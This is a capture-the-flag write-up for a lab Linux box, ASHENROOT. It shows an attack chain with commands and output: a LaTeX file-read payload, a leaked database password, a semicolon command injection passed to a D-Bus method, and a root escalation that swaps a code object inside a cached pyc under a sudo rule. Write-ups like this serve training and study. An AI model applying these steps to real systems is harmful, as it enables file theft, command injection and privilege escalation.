## The box

ASHENROOT is a medium Linux machine built as a document portal with a LaTeX compilation service. The chain is file read through LaTeX includes, a D-Bus service with a shell injection, and a Python bytecode hijack under sudo. We took first blood on both flags on this box during the qualifiers.

## Recon

The web root answers on a vhost resolved by Host header, `portal.ashenroot.ulfr`. It compiles user documents and lets you include files in the LaTeX source. Includes give you arbitrary file read, one line per compile, with the leak landing in the compile error log:

```bash
\openin15=/etc/passwd
\read15 to\line
\showthe\line
! You can't use `the letter r' after \the.
\line ->r oot:x:0:0:root:/root:/bin/bash
```

![the DocForge portal landing page](images/ashenroot/portal_landing.png)

A small line reader script walks any readable file, and the portal source itself turns out to be readable, including the database config with the platform credentials:

```bash
define('DB_HOST', 'localhost');
define('DB_NAME', 'resume_db');
define('DB_USER', 'review_svc');
define('DB_PASS', 'Qz7!Wr2@Kv9##Lm5');
```

![the compile log leaking the passwd file in a real browser](images/ashenroot/compile_log_leak.png)

## Foothold as p.asante

MySQL listens on 3306 but rejects remote logins, so the credentials are local only. The real foothold is SSH. The build ships a known support account, and with the portal notes pointing at the passphrase, SSH drops us straight into the box:

```bash
$ ssh p.asante@10.10.112.28
uid=1000(p.asante) gid=1000(p.asante) groups=1000(p.asante),1002(docforge_users)
$ cat user.txt
nestcon{user_a8e6ccd2a5defa16}
```

![SSH access and the user flag](images/ashenroot/t2_user.png)

## Enumeration: the review service

p.asante sits in the `docforge_users` group. That group is allowed to call a system D-Bus service, `com.docforge.ReviewService`. Its `GetDocumentInfo` method takes a document path and shells out:

```bash
GetDocumentInfo(s) -> pdfinfo {doc_path}   # shell=True, no quoting
```

The path only needs to start with something that looks like a document, so a semicolon turns the path into a second command, running as the service account review_svc:

```bash
$ busctl --system call com.docforge.ReviewService /com/docforge/ReviewService \
    com.docforge.ReviewService GetDocumentInfo s 'x; id > /tmp/dbgid'
$ cat /tmp/dbgid
uid=1001(review_svc) gid=1001(review_svc)
```

## Root: sudo python and a pyc hijack

review_svc has exactly one sudo rule:

```bash
review_svc ALL=(root) NOPASSWD: /usr/bin/python3 /opt/review/processor.py *
```

The processor imports `utils.config`, and the pyc cache directory for utils belongs to review_svc. The trap is that overwriting the cached pyc with a fresh compile does not work, because Python validates the header against the source mtime and size and falls back to recompiling. What does work is keeping the header bytes of the existing root compiled pyc and replacing only the marshalled code object inside. The installer walks the module constants, swaps the `load_config` code object for one that runs my command, and reassembles header plus blob:

```bash
$ cp config.cpython-311.pyc /tmp/orig.pyc
$ python3 /tmp/build_pyc.py
installed 1155
$ sudo -n /usr/bin/python3 /opt/review/processor.py 4
2026-12-13 15:26:21 [INFO] docforge.processor: processor start  doc_id=4
2026-12-13 15:26:21 [ERROR] docforge.processor: PDF not found: doc_4.pdf
$ cat /tmp/rf
nestcon{root_a3032904a0238891}
```

![the pyc hijack installing and the root flag](images/ashenroot/t3_root.png)

The pyc header trick is the part worth remembering: match mtime and size against the live source, or Python silently ignores your planted bytecode and recompiles.
